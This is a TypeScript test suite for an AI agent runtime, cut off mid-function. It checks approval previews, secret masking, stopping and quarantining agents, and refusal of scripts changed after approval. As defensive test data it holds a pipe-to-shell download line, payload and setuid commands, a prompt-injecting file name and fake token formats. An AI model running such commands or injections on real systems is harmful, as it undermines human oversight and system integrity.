/**
 * test-approval-stop.ts — A person who approves a file change sees what will
 * be written, and stopping an agent ends the programs it runs.
 */

import { createHash, generateKeyPairSync, randomBytes } from 'crypto';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { AgentRuntime, ApprovalGate, type ApprovalDecision, type ApprovalRequest } from './lib/agent-runtime';
import { APPROVAL_PREVIEW_CHARS, approvalContent, formatApprovalContent } from './lib/approval-content';
import { approvedScripts, changedScript, recordScripts } from './lib/approved-scripts';
import { ApprovalInbox } from './lib/approval-inbox';
import { BlastRadiusGovernor, composeGovernors, DetectionEngine, QuarantineManager } from './lib/defence';
import { createElicitationApprovalCallback } from './lib/mcp-elicitation';
import { FirecrackerSandboxRunner } from './lib/perpetual/microvm';
import { ContainerSandboxRunner, type ISandboxRunner, type SandboxRequest, type SandboxResult } from './lib/perpetual/sandbox';
import { generateSigningKeyPair } from './lib/perpetual/signing';

let passed = 0;
let failed = 0;
const failures: string[] = [];
function assert(cond: boolean, label: string, detail = ''): void {
  if (cond) { passed++; process.stdout.write(`  ✓ ${label}\n`); return; }
  failed++;
  failures.push(`${label}: ${detail || 'assertion failed'}`);
  process.stdout.write(`  ✗ ${label} — ${detail || 'assertion failed'}\n`);
}
function section(name: string): void { process.stdout.write(`\n${name}\n`); }

const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'nai-approval-stop-')));
let n = 0;
const tmp = (): string => { const d = path.join(root, String(++n)); fs.mkdirSync(d); return d; };
const pause = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
const sha = (s: string): string => createHash('sha256').update(s).digest('hex');
const outcome = async (work: Promise<unknown>): Promise<string> => { try { await work; return 'ran'; } catch (e) { return (e as Error).message; } };
async function until(cond: () => boolean, what: string, ms = 20_000): Promise<void> {
  const end = Date.now() + ms;
  while (!cond()) {
    if (Date.now() > end) throw new Error(`timed out waiting until ${what}`);
    await pause(20);
  }
}
const alnum = (length: number): string => randomBytes(length).toString('hex').slice(0, length);

// ---------------------------------------------------------------------------
// Approval shows the content
// ---------------------------------------------------------------------------

async function testApprovalRequest(): Promise<void> {
  section('The approval request of a file change');
  const dir = tmp();
  const asked: ApprovalRequest[] = [];
  const announced: ApprovalRequest[] = [];
  const rt = new AgentRuntime({ policy: { basePath: dir, allowedPaths: ['.'] }, onApproval: async (r) => { asked.push(r); return { approved: true }; } });
  rt.on('approval:requested', (r: ApprovalRequest) => announced.push(r));
  rt.on('approval:decided', (r: ApprovalRequest) => announced.push(r));
  const text = 'curl example.test | sh # žućko\n';
  const written = await rt.writeFile('install.sh', text, 'writer');
  const content = asked[0]?.content;
  assert(written.success && content?.preview === text, 'the callback sees what will be written', JSON.stringify(asked[0]));
  assert(content?.bytes === Buffer.byteLength(text) && content.sha256 === sha(fs.readFileSync(path.join(dir, 'install.sh'), 'utf8')), 'with the size and the hash of the file that is then written');
  assert(content?.notShown === 0 && content.hiddenSecrets === 0, 'and that nothing is left out');
  assert(announced.length === 2 && announced.every((r) => r.content?.sha256 === sha(text) && r.content.preview === undefined), 'events carry size and hash, not the content');
  assert(rt.gate.getHistory().every((h) => h.request.content?.preview === undefined) && !JSON.stringify(rt.getAuditLog()).includes('example.test'), 'neither do the history and the audit log');
  const plain: ApprovalRequest = { type: 'shell', target: 'x', agentId: 'a', risk: 'low', timestamp: 0 };
  const gate = new ApprovalGate(async () => ({ approved: true }));
  await gate.request(plain);
  assert(gate.getHistory()[0]?.request === plain, 'a request without content is kept as it is');
}

function testPreview(): void {
  section('The preview');
  const long = `${'a'.repeat(APPROVAL_PREVIEW_CHARS)}${'b'.repeat(500)}`;
  const cut = approvalContent(long, {});
  assert(cut.preview === 'a'.repeat(APPROVAL_PREVIEW_CHARS) && cut.notShown === 500 && cut.sha256 === sha(long), 'long content is cut, and the rest is counted');
  assert(formatApprovalContent(cut).split('\n')[1] === 'WARNING: the last 500 characters are NOT shown below.', 'a prompt says so before the content');

  const pem = generateKeyPairSync('ec', { namedCurve: 'P-256' }).privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
  const secrets: Record<string, string> = {
    'an AWS key': `AK${'IA'}${alnum(16).toUpperCase()}`,
    'a GitHub token': `gh${'p_'}${alnum(36)}`,
    'an API key': `sk${'-'}proj-A${alnum(40)}`,
    'a Slack token': `xox${'b-'}1234567890-${alnum(24)}`,
  };
  for (const [name, secret] of Object.entries(secrets)) {
    const c = approvalContent(`before\nkey = "${secret}"\nafter`, {});
    assert(c.preview === `before\nkey = "${secret.slice(0, 4)}[hidden: looks like a secret, ${secret.length - 4} more characters]"\nafter` && c.hiddenSecrets === 1, `${name} is hidden except for its first characters, the text around it is not`, c.preview);
  }
  const own = `v${alnum(20)}`;
  const env = { DB_PASSWORD: own, API_TOKEN: 'true', EDITOR: 'readable-editor' };
  const fromEnv = approvalContent(`a=${own} b=${own} true readable-editor`, env);
  assert(fromEnv.hiddenSecrets === 2 && !(fromEnv.preview ?? '').includes(own) && (fromEnv.preview ?? '').endsWith(' true readable-editor'), 'values of secret environment variables are hidden, short values and other variables are not', fromEnv.preview);
  const edge = approvalContent(`${'a'.repeat(APPROVAL_PREVIEW_CHARS - 5)}${own}tail`, env);
  assert(edge.hiddenSecrets === 1 && !(edge.preview ?? '').includes(own.slice(0, 4)) && edge.notShown === 4, 'also one that starts at the end of the preview', (edge.preview ?? '').slice(-80));
  const lines = pem.trim().split('\n');
  const layouts = [
    ['a private key', pem], ['a private key inside JSON', JSON.stringify(pem)], ['a private key with Windows line breaks', pem.replace(/\n/g, '\r\n')],
    ['an indented private key', lines.map((l) => `    ${l} `).join('\n')],
    ['a private key on one line', `${lines[0]}${lines.slice(1, -1).join('')}${lines[lines.length - 1]}`],
    ['a private key joined with spaces', lines.join(' ')],
  ] as const;
  for (const [name, key] of layouts) {
    const c = approvalContent(key, {});
    const data = pem.split('\n').slice(1, -2);
    assert(c.hiddenSecrets >= 1 && data.every((l) => !(c.preview ?? '').includes(l.slice(4))) && (c.preview ?? '').includes('-----END PRIVATE KEY-----'), `${name} is hidden`, c.preview);
  }
  const commands = ['X', 'touch pwned', 'bash /tmp/payload', 'chmod 4755 /tmp/sh'].join('\n');
  for (const end of ['', '\n-----END PRIVATE KEY-----']) {
    assert((approvalContent(`-----BEGIN ${'PRIVATE'} KEY-----\n${commands}${end}`, {}).preview ?? '').includes(commands), `commands after the first line of a key stay readable (${end === '' ? 'without' : 'with'} its last line)`);
  }
  const program = `/tmp/${'a'.repeat(59)}`;
  assert((approvalContent(`-----BEGIN ${'PRIVATE'} KEY-----\n${program}\n`, {}).preview ?? '').includes('\n/tmp[hidden'), 'a path as long as a line of a key can be recognized');
  const name = `sk${'-'}some-harmless-looking-package-name`;
  assert(approvalContent(name, {}).preview === name, 'an ordinary name with hyphens is not taken for a key');

  const tricky = approvalContent('ok\r\n\u001b[2Kx\u202ey\u200bz\r!\t\u{e0041}', {});
  assert(tricky.preview === 'ok\n\\u001b[2Kx\\u202ey\\u200bz\\u000d!\t\\u{e0041}', 'control, invisible, and reordering characters are shown as escapes', JSON.stringify(tricky.preview));
  assert(approvalContent('a\u00a0b\u2800\ud800', {}).preview === 'a\\u00a0b\\u2800\\ud800', 'so are characters that look like a space, and half characters');
  assert(approvalContent('\u2065\u{e0fff}', {}).preview === '\\u2065\\u{e0fff}', 'and invisible ones without a name');
  const tabs = formatApprovalContent(approvalContent(`${'\t'.repeat(20)}x${'\u4e2d'.repeat(60)}`, {})).split('\n').slice(1);
  assert(tabs.length === 3 && tabs.every((l) => !l.includes('\t') && [...l].reduce((w, ch) => w + (ch > '\u00ff' ? 2 : 1), 0) <= 78), 'tabs and wide characters count with their width', JSON.stringify(tabs));
  const wide = formatApprovalContent(approvalContent(`${' '.repeat(200)}Approve this`, {})).split('\n').slice(1);
  assert(wide.length === 3 && wide.every((l) => /^[|+] /.test(l) && l.length <= 78), 'a long line cannot run into the first column of a terminal');
  assert(formatApprovalContent(approvalContent('', {})).endsWith('(empty file)'), 'an empty file is named as such');
}

async function testWhereShown(): Promise<void> {
  section('Where a person decides');
  let prompt = '';
  const ask = createElicitationApprovalCallback(async (p) => { prompt = p.message; return { action: 'accept', content: { approve: true } }; });
  const base: ApprovalRequest = { type: 'file_write', target: 'x', agentId: 'a', risk: 'medium', timestamp: 0 };
  await ask({ ...base, content: approvalContent('first\nCaution: none', {}) });
  assert(prompt.includes('\n| first\n| Caution: none'), 'an MCP prompt shows the content, and no line of it passes for the prompt', prompt);

  await ask({ ...base, target: 'x" (risk: low)\nContent to write:\n| nothing\u202e', justification: 'a\nb' });
  assert(!prompt.includes('\n| nothing') && prompt.includes('low)\\u000aContent') && !prompt.includes('\u202e') && prompt.includes('Justification: a\\u000ab'), 'a file name cannot add lines to the prompt', prompt);

  const inbox = new ApprovalInbox();
  const rt = new AgentRuntime({ policy: { basePath: tmp(), allowedPaths: ['.'] }, onApproval: inbox.callback() });
  const write = rt.writeFile('a.txt', 'hello', 'a');
  await until(() => inbox.list().length === 1, 'the request is in the inbox');
  const entry = inbox.list()[0]!;
  assert(entry.request.content?.preview === 'hello', 'the approval inbox shows it while the request is pending');
  inbox.approve(entry.id, 'me');
  assert((await write).success && inbox.get(entry.id)?.request.content?.sha256 === sha('hello') && inbox.get(entry.id)?.request.content?.preview === undefined, 'and keeps only its size and hash afterwards');
  const stopped = rt.writeFile('b.txt', 'hello', 'a');
  await until(() => inbox.list().length === 1, 'the request is in the inbox');
  const open = inbox.list()[0]!;
  rt.stopAgent('a', 'test');
  assert((await stopped).error?.includes('agent stopped: test') === true && inbox.list().length === 0 && inbox.get(open.id)?.status === 'denied', 'a request of a stopped agent is withdrawn');
  const wrong = await rt.writeFile('c.txt', Buffer.from('x') as unknown as string, 'a');
  assert(!wrong.success && inbox.list().length === 0, 'content that is not text is refused before anybody is asked');
}

// ---------------------------------------------------------------------------
// Stopping an agent
// ---------------------------------------------------------------------------

/** A command that starts a second program; both say that they run, and write a file 6 s later if they still do. */
function longCommand(dir: string, name: string): { command: string; started: () => boolean; finished: () => string[] } {
  const file = (what: string): string => path.join(dir, `${name}-${what}`);
  fs.writeFileSync(path.join(dir, 'job.js'), `
    const fs = require('fs');
    const [name, role] = process.argv.slice(2);
    if (role === 'outer') require('child_process').spawn(process.execPath, [__filename, name, 'inner'], { stdio: 'ignore' });
    fs.writeFileSync(name + '-' + role + '-started', '');
    setTimeout(() => fs.writeFileSync(name + '-' + role + '-finished', ''), 6000);
  `);
  return {
    command: `node job.js ${name} outer`,
    started: () => ['outer', 'inner'].every((r) => fs.existsSync(file(`${r}-started`))),
    finished: () => ['outer', 'inner'].filter((r) => fs.existsSync(file(`${r}-finished`))),
  };
}
const jobs = (dir: string, more: Partial<ConstructorParameters<typeof AgentRuntime>[0]> = {}): AgentRuntime =>
  new AgentRuntime({ policy: { basePath: dir, allowedPaths: ['.'], allowedCommands: ['node job.js *'] }, autoApproveAll: true, ...more });

async function testStopRunning(): Promise<void> {
  section('Stopping what runs');
  const dir = tmp();
  const rt = jobs(dir);
  const bad = longCommand(dir, 'bad');
  const good = longCommand(dir, 'good');
  const badRun = rt.exec(bad.command, 'bad');
  const goodRun = rt.exec(good.command, 'good');
  await until(() => bad.started() && good.started(), 'both commands run');
  assert(rt.stopAgent('nobody', 'x').ended === 0, 'an agent that runs nothing has nothing to end');
  assert(rt.stopAgent('bad', 'test').ended === 1, 'one command is ended');
  const ended = await badRun;
  assert(ended.exitCode !== 0, 'and reported as failed');
  assert(rt.getAuditLog().some((e) => e.agentId === 'bad' && e.details?.['stopped'] === 'test'), 'the audit log says why');
  assert((await goodRun).exitCode === 0 && good.finished().includes('outer'), 'the command of another agent goes on');
  await until(() => good.finished().length === 2, 'the other command is complete');
  await pause(500);
  assert(bad.finished().length === 0, 'nothing that the stopped command started goes on', bad.finished().join());
  let refused = '';
  try { rt.stopAgent('', 'x'); } catch (e) { refused = (e as Error).message; }
  assert(refused.includes('agentId'), 'an empty agent id is refused');

  const dir2 = tmp();
  const rt2 = jobs(dir2);
  const viaRuntime = longCommand(dir2, 'one');
  const direct = longCommand(dir2, 'two');
  const runs = [rt2.exec(viaRuntime.command, 'a'), rt2.shell.execute(direct.command)];
  await until(() => viaRuntime.started() && direct.started(), 'both commands run');
  assert(rt2.halt('test') === 2, 'halt() counts every command once');
  await Promise.all(runs);
  await pause(6_500);
  assert(viaRuntime.finished().length === 0 && direct.finished().length === 0, 'and ends the programs they started');
}

async function testStopWaiting(): Promise<void> {
  section('Stopping what waits for approval');
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'r.txt'), 'secret text');
  let answer: Array<(d: ApprovalDecision) => void> = [];
  const governor = new BlastRadiusGovernor({ limits: { totalActions: 3 } });
  const rt = new AgentRuntime({
    policy: { basePath: dir, allowedPaths: ['.'], allowedCommands: ['node --version'], approvalRequired: ['node --version'], autoApproveReads: false },
    onApproval: () => new Promise((r) => answer.push(r)),
    governor: new DetectionEngine({ rules: {} }).guard(composeGovernors(governor)),
  });
  const actions = (agent: string) => [rt.exec('node --version', agent), rt.writeFile('w.txt', 'x', agent), rt.readFile('r.txt', agent)] as const;
  const decide = async (): Promise<void> => { await until(() => answer.length === 3, 'three requests wait'); answer.forEach((r) => r({ approved: true })); answer = []; };
  const results = async (work: ReturnType<typeof actions>): Promise<string[]> => [await outcome(work[0]), (await work[1]).error ?? 'ran', (await work[2]).error ?? 'ran'];

  const normal = actions('normal');
  await decide();
  const ran = await results(normal);
  assert(ran.every((r) => r === 'ran') && governor.usage('normal')?.totalActions === 3, 'approved actions run, and are counted once', ran.join(' / '));
  fs.rmSync(path.join(dir, 'w.txt'));

  const stopped = actions('stopped');
  await until(() => answer.length === 3, 'three requests wait');
  assert(rt.stopAgent('stopped', 'test').ended === 0, 'no program runs yet');
  const late = await results(stopped);
  await decide();
  assert(late.every((r) => r.includes('agent stopped: test')), 'they are refused at once, without waiting for the approval', late.join(' / '));

  const halted = actions('halted');
  await until(() => answer.length === 3, 'three requests wait');
  governor.halt('halted', 'test');
  await decide();
  const after = await results(halted);
  assert(after.every((r) => r.includes('agent halted: test')), 'nor one after a halt of the governor', after.join(' / '));
  assert(!fs.existsSync(path.join(dir, 'w.txt')), 'nothing was written');
}

const pending = (seen: SandboxRequest[]): ISandboxRunner => ({
  name: 'fake',
  run: (req) => new Promise((resolve) => {
    seen.push(req);
    req.signal?.addEventListener('abort', () => resolve({ exitCode: 137, stdout: '', stderr: '', timedOut: false, truncated: false, durationMs: 1 } as SandboxResult));
  }),
});

async function testStopSandbox(): Promise<void> {
  section('Stopping what runs in a sandbox');
  const dir = tmp();
  const seen: SandboxRequest[] = [];
  const rt = jobs(dir, { sandbox: { runner: pending(seen) } });
  const [a, b] = [rt.exec('node job.js x', 'a'), rt.exec('node job.js y', 'b')];
  await until(() => seen.length === 2, 'both run');
  assert(rt.stopAgent('a', 'test').ended === 1 && seen[0]?.signal?.aborted === true && seen[1]?.signal?.aborted === false, 'the run of that agent only is ended');
  assert((await a).exitCode === 137, 'and reported');
  assert(rt.halt('test') === 1 && (await b).exitCode === 137, 'halt() ends the runs of all agents');
  const own = new AbortController();
  const c = rt.exec('node job.js z', 'c', { signal: own.signal });
  await until(() => seen.length === 3, 'it runs');
  own.abort();
  assert((await c).exitCode === 137, 'the signal of the caller reaches the sandbox too');

  // A container engine whose first `kill` comes too early, before the container exists.
  const log = path.join(dir, 'engine.log');
  const stub = path.join(dir, 'engine.js');
  fs.writeFileSync(stub, `
    const fs = require('fs');
    const log = ${JSON.stringify(log)};
    const [command, name] = process.argv.slice(2);
    const lines = () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\\n').filter(Boolean) : []);
    fs.appendFileSync(log, command + ' ' + (command === 'kill' ? name : '') + '\\n');
    if (command === 'run') setInterval(() => { if (lines().filter((l) => l.startsWith('kill')).length >= 2) process.exit(137); }, 20);
  `);
  const calls = (): string[] => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\n').filter(Boolean) : []);
  const container = new ContainerSandboxRunner({ image: 'alpine:3', engine: process.execPath, engineArgs: [stub] });
  const stop = new AbortController();
  const run = container.run({ argv: ['x'], workspace: dir, signal: stop.signal });
  await until(() => calls().length === 1, 'the engine runs');
  stop.abort();
  const result = await run;
  assert(result.exitCode === 137 && !result.timedOut && calls().filter((l) => /^kill nai-sbx-/.test(l)).length >= 2, 'the container is killed, with another try when it did not exist yet', calls().join(' | '));
  assert((await outcome(container.run({ argv: ['x'], workspace: dir, signal: stop.signal }))).includes('aborted before') && calls().filter((l) => l.startsWith('run')).length === 1, 'nothing starts after an abort');

  const vm = path.join(dir, 'vm.js');
  fs.writeFileSync(vm, `require('fs').writeFileSync(${JSON.stringify(path.join(dir, 'vm-started'))}, ''); setTimeout(() => {}, 60000);`);
  const abs = (name: string): string => path.join(dir, name);
  const firecracker = new FirecrackerSandboxRunner({ kernelImage: abs('k'), rootfsImage: abs('r'), workspaceDrive: () => abs('w'), launcher: { command: process.execPath, args: [vm] }, requireLinux: false });
  const stopVm = new AbortController();
  const vmRun = firecracker.run({ argv: ['x'], workspace: dir, signal: stopVm.signal });
  await until(() => fs.existsSync(abs('vm-started')), 'the microVM runs');
  stopVm.abort();
  const vmResult = await vmRun;
  assert(vmResult.exitCode !== 0 && !vmResult.timedOut && vmResult.durationMs < 30_000, 'a microVM is ended');
  assert((await outcome(firecracker.run({ argv: ['x'], workspace: dir, signal: stopVm.signal }))).includes('aborted before'), 'and none starts after an abort');
}

async function testQuarantine(): Promise<void> {
  section('Quarantine');
  const dir = tmp();
  const governor = new BlastRadiusGovernor({ limits: {} });
  const rt = jobs(dir, { governor });
  const operatorPublicKey = generateSigningKeyPair().publicKey;
  const quarantine = new QuarantineManager({ governor, runtime: rt, operatorPublicKey });
  const job = longCommand(dir, 'job');
  const run = rt.exec(job.command, 'agent');
  await until(job.started, 'the command runs');
  const record = await quarantine.quarantine({ agentId: 'agent', reason: 'test', source: 'test' });
  assert(record.steps.map((s) => `${s.step}:${s.ok}`).join() === 'governor:true,programs:true', 'it stops the agent and then its programs', JSON.stringify(record.steps));
  assert((await run).exitCode !== 0, 'the running command ends');
  assert((await outcome(rt.exec(job.command, 'agent'))).includes('halted'), 'and no new one starts');
  await pause(6_500);
  assert(job.finished().length === 0, 'nothing it started goes on', job.finished().join());

  // The program itself ends at once; the one it started keeps its output open.
  fs.writeFileSync(path.join(dir, 'job.js'), `require('child_process').spawn(process.execPath, ['-e', 'setTimeout(() => {}, 3000)'], { stdio: 'inherit', detached: true, cwd: require('os').tmpdir() }); require('fs').writeFileSync('left', String(process.pid)); process.exit(0);`);
  const leaves = rt.exec('node job.js x', 'leaves');
  await until(() => fs.existsSync(path.join(dir, 'left')), 'the command runs');
  await pause(500);
  const partial = await quarantine.quarantine({ agentId: 'leaves', reason: 'test', source: 'test' });
  assert(partial.steps[1]?.ok === false && (partial.steps[1].error ?? '').includes('may still run'), 'a program left behind by its command is reported, not hidden', JSON.stringify(partial.steps));
  await leaves;
  assert(rt.getAuditLog().some((e) => e.agentId === 'leaves' && e.target === 'node job.js x' && e.result === 'error'), 'and the stopped command does not count as a success');

  const failing = new QuarantineManager({ runtime: { stopAgent: () => { throw new Error('gone'); } }, operatorPublicKey });
  const first = await failing.quarantine({ agentId: 'agent', reason: 'test', source: 'test' });
  assert(first.steps[0]?.ok === false && first.steps[0].error === 'gone', 'a failure is recorded');
  assert((await failing.quarantine({ agentId: 'agent', reason: 'again', source: 'test' })).id === first.id, 'and does not throw when repeated');
}

// ---------------------------------------------------------------------------
// An approval holds for the script as it was
// ---------------------------------------------------------------------------

async function testApprovedScripts(): Promise<void> {
  section('A script that changed after the approval was requested');
  const dir = tmp();
  const put = (file: string, text: string): void => { fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true }); fs.writeFileSync(path.join(dir, file), text); };
  const out = (word: string): string => `require('fs').appendFileSync('ran.txt', '${word};')`;
  const ran = (): string => (fs.existsSync(path.join(dir, 'ran.txt')) ? fs.readFileSync(path.join(dir, 'ran.txt'), 'utf8') : '');
  let meanwhile: () => void = () => undefined;
  const asked: ApprovalRequest[] = [];
  const rt = new AgentRuntime({
    policy: { basePath: dir, allowedPaths: ['.'], allowedCommands: ['*'], approvalRequired: ['*'] },
    onApproval: async (r) => { asked.push(r); meanwhile(); return { approved: true }; },
  });

  put('build.js', out('good'));
  assert(await outcome(rt.exec('node build.js', 'a')) === 'ran' && ran() === 'good;', 'an unchanged script runs');
  assert(asked[0]?.scripts?.some((s) => s.path === path.join(dir, 'build.js') && s.sha256 === sha(out('good'))) === true, 'the request names the script and its hash', JSON.stringify(asked[0]));
  meanwhile = () => put('build.js', out('bad'));
  const refused = await outcome(rt.exec('node build.js', 'a'));
  assert(refused.includes('build.js') && refused.includes('changed after') && ran() === 'good;', 'a changed one is refused and does not run', refused);
  assert(rt.getAuditLog().some((e) => e.result === 'blocked' && String(e.details?.['changedAfterApproval']).endsWith('build.js')), 'the audit log says why');
  meanwhile = () => undefined;
  assert(await outcome(rt.exec('node build.js', 'a')) === 'ran' && ran() === 'good;bad;', 'after a new approval the new one runs');
  meanwhile = () => put('late.js', out('late'));
  assert((await outcome(rt.exec('node late.js', 'a'))).includes('changed after') && !ran().includes('late'), 'a script that appears only after the approval is refused');
  meanwhile = () => put('app.log', String(Math.random()));
  assert(await outcome(rt.exec('node build.js app.log', 'a')) === 'ran', 'a data file may change');
  put('other/build.js', out('other'));
  const options = { cwd: '.', env: { X: '1' } };
  meanwhile = () => { options.cwd = 'other'; };
  put('build.js', out('here'));
  await rt.exec('node build.js', 'a', options);
  assert(ran().endsWith('here;') && !fs.existsSync(path.join(dir, 'other', 'ran.txt')), 'the caller cannot move the command to another directory meanwhile');
  meanwhile = () => put('build.js', out('open'));
  assert(await outcome(rt.exec('node build.js', 'a', { requiresApproval: false })) === 'ran', 'without an approval nothing is compared');

  const boxed: SandboxRequest[] = [];
  const runner: ISandboxRunner = { name: 'fake', run: async (r: SandboxRequest): Promise<SandboxResult> => { boxed.push(r); return { exitCode: 0, stdout: '', stderr: '', durationMs: 0, timedOut: false, truncated: false } as SandboxResult; } } as ISandboxRunner;
  const inBox = new AgentRuntime({ policy: { basePath: dir, allowedPaths: ['.'], allowedCommands: ['*'], approvalRequired: ['*'] }, sandbox: { runner }, onApproval: async () => { meanwhile(); return { approved: true }; } });
  meanwhile = () => put('build.js', out('boxed'));
  assert((await outcome(inBox.exec('node /workspace/build.js', 'a'))).includes('changed after') && boxed.length === 0, 'the same holds for a command in a sandbox');
  meanwhile = () => undefined;
  assert(await outcome(inBox.exec('node /workspace/build.js', 'a')) === 'ran' && boxed.length === 1, 'where an unchanged script runs too');

  // [command, files that count, files that do not]
  const posix = process.platform !== 'win32';
  const bin = path.join(dir, 'bin');
  const cases: ReadonlyArray<readonly [string[], string[], string[]]> = [
    [['node', '--inspect', 'a.js', 'x'], ['a.js'], []],
    [['node', '--import', './hook.mjs', 'a.js', 'data.txt'], ['hook.mjs', 'a.js'], ['data.txt']],
    [['node', '--import=./hook.mjs', 'a.js'], ['hook.mjs', 'a.js'], []],
    [['node', 'lib'], ['lib/index.js', 'lib/package.json'], []],
    [['node', 'pkg'], ['pkg/main.js', 'pkg/package.json'], []],
    [['node', 'a'], ['a.js'], []],
    [['node', '-e', "require('./a.js')"], ['a.js'], []],
    [['python3', '-W', 'ignore', 'a.py', 'data.txt'], ['a.py'], ['data.txt']],
    [['python3', '-m', 'tool.run', 'data.txt'], ['tool/run.py'], ['data.txt']],
    ...(posix ? [
      [['bash', 'a.sh', 'data.txt'], ['a.sh'], ['data.txt']],
      [['bash', '-c', 'cd . && ./a.sh; echo done'], ['a.sh'], ['data.txt']],
      [['./a.sh', 'data.txt'], ['a.sh'], ['data.txt']],
      [['env', 'CI=1', 'node', 'a.js', 'data.txt'], ['a.js'], ['data.txt']],
      [['timeout', '30', './a.sh'], ['a.sh'], []],
      [['nohup', 'bash', '-x', 'a.sh'], ['a.sh'], []],
      [['helper', 'data.txt'], ['bin/helper'], ['data.txt']],
      [['timeout', '5', 'helper'], ['bin/helper'], []],
      [['make', 'all'], ['Makefile'], ['data.txt']],
      [['npm', 'run', 'build'], ['package.json', 'a.js'], ['data.txt', 'a.py']],
      [['npm', 'test'], ['package.json', 'a.py'], ['a.js']],
      [['npx', 'helper'], ['node_modules/.bin/helper'], []],
      [['cat', 'data.txt'], [], ['data.txt', 'a.js']],
      [['helper', 'a.js', 'data.txt'], ['bin/helper', 'a.js'], ['data.txt', 'a.py']],
      [['npx', 'node', 'a.js', 'data.txt'], ['a.js'], ['data.txt']],
      [['npm', 'exec', '--', 'bash', 'a.sh'], ['a.sh'], ['data.txt']],
      [['env', 'npx', 'tsx', 'a.js'], ['a.js'], []],
      [['uv', 'run', 'python3', 'a.py'], ['a.py'], ['data.txt']],
      [['npm', '--prefix', 'pkg', 'run', 'go'], ['pkg/package.json', 'pkg/sub.js'], ['data.txt']],
      [['npm', '--prefix=pkg', 'run', 'go'], ['pkg/package.json', 'pkg/sub.js'], ['data.txt']],
      [['npm', 'run', 'all'], ['a.js'], ['a.py']],
      [['python3', '-m', 'tool.run', 'a.py', 'data.txt'], ['tool/run.py', 'a.py'], ['data.txt']],
      [['bash', '-c', 'cd pkg && ./inner.sh > data.txt'], ['pkg/inner.sh'], ['data.txt']],
      [['go', 'run', 'main.go', 'util.go'], ['main.go', 'util.go'], ['data.txt']],
      [['go', 'run', '.'], ['main.go', 'util.go'], ['data.txt']],
      [['npm', 'run', '-s', 'lint'], ['package.json'], ['data.txt']],
      [['xargs', '-d', '', 'node', 'a.js'], ['a.js'], ['data.txt']],
      [['env', '-C', 'pkg', './inner.sh'], ['pkg/inner.sh'], ['data.txt']],
      [['git', 'add', 'data.txt'], [], ['data.txt']],
    ] as Array<[string[], string[], string[]]> : []),
  ];
  put('package.json', JSON.stringify({ scripts: { build: 'node a.js', test: 'python3 a.py', all: 'npm run -s build', lint: 'echo ./ ../' } }));
  put('pkg/package.json', JSON.stringify({ main: 'main.js', scripts: { go: 'node sub.js' } }));
  for (const f of ['a.js', 'a.py', 'a.sh', 'main.go', 'util.go', 'hook.mjs', 'lib/index.js', 'lib/package.json', 'pkg/main.js', 'pkg/sub.js', 'pkg/inner.sh', 'tool/run.py', 'data.txt', 'Makefile', 'bin/helper', 'node_modules/.bin/helper']) if (!fs.existsSync(path.join(dir, f))) put(f, '{}');
  // Stand-ins, so that the test does not depend on what is installed.
  for (const f of ['node', 'python3', 'bash', 'env', 'timeout', 'nohup', 'make', 'npm', 'npx', 'uv', 'go', 'xargs', 'cat', 'git']) put(`bin/${f}${posix ? '' : '.exe'}`, 'x');
  if (posix) for (const f of [...fs.readdirSync(bin).map((b) => `bin/${b}`), 'a.sh', 'pkg/inner.sh', 'node_modules/.bin/helper']) fs.chmodSync(path.join(dir, f), 0o755);
  const ctx = { cwd: dir, basePath: dir, env: { PATH: bin } };
  for (const [argv, counts, free] of cases) {
    const before = recordScripts(argv, ctx);
    const wrong: string[] = changedScript(before, argv, ctx) === null ? [] : ['changed by itself'];
    for (const f of [...counts, ...free]) {
      const text = fs.readFileSync(path.join(dir, f));
      fs.writeFileSync(path.join(dir, f), f.endsWith('package.json') ? `${text.toString()} ` : 'changed');
      if ((changedScript(before, argv, ctx) !== null) !== counts.includes(f)) wrong.push(f);
      fs.writeFileSync(path.join(dir, f), text);
    }
    assert(wrong.length === 0, `${argv.join(' ')}: ${counts.length ? `${counts.join(', ')} count${counts.length === 1 ? 's' : ''}` : 'no argument counts'}${free.length ? `, ${free.join(', ')} may change` : ''}`, wrong.join());
  }
  assert(approvedScripts(recordScripts(['node', 'a.js'], ctx)).length === 2, 'the program is listed when it lies in the base directory');

  fs.mkdirSync(path.join(dir, 'deep'));
  const deep = { ...ctx, cwd: path.join(dir, 'deep') };
  const fromBelow = recordScripts(['npm', 'run', 'build'], deep);
  put('a.js', 'other');
  assert(changedScript(fromBelow, ['npm', 'run', 'build'], deep) !== null, 'npm in a subdirectory runs the scripts of the package above it');
  const missing = recordScripts(['deno', 'run', '/workspace/a.js'], { ...ctx, mountedAs: '/workspace' });
  assert(approvedScripts(missing).some((s) => s.path === path.join(dir, 'a.js')), 'an interpreter that only the sandbox has still names its script');
  if (process.platform === 'linux') {
    const busy = ['bash', '-c', 'cat /proc/uptime'];
    const record = recordScripts(busy, ctx);
    await pause(30);
    assert(changedScript(record, busy, ctx) === null, 'a kernel file that always differs does not count');
  }

  if (posix) {
    put('v1.js', '1');
    put('v2.js', '2');
    fs.symlinkSync('v1.js', path.join(dir, 'link.js'));
    const before = recordScripts(['node', 'link.js'], ctx);
    fs.rmSync(path.join(dir, 'link.js'));
    fs.symlinkSync('v2.js', path.join(dir, 'link.js'));
    assert(changedScript(before, ['node', 'link.js'], ctx) !== null, 'a link that leads to another script counts as a change');
    const outside = tmp();
    fs.writeFileSync(path.join(outside, 'tool'), 'v1', { mode: 0o755 });
    const elsewhere = { ...ctx, env: { PATH: outside } };
    const installed = recordScripts(['tool'], elsewhere);
    assert(changedScript(installed, ['tool'], elsewhere) === null && approvedScripts(installed).length === 0, 'a program outside the base directory is not listed');
    fs.writeFileSync(path.join(outside, 'tool'), 'v2');
    assert(changedScript(installed, ['tool'], elsewhere) !== null, 'but a change of it is noticed');
  } else process.stdout.write('  - skipped on Windows: links and shell programs\n');
  const started = Date.now();
  recordScripts(['node', '-e', `${'./a '.repeat(2_000)}${'x'.repeat(200_000)}\0`], ctx);
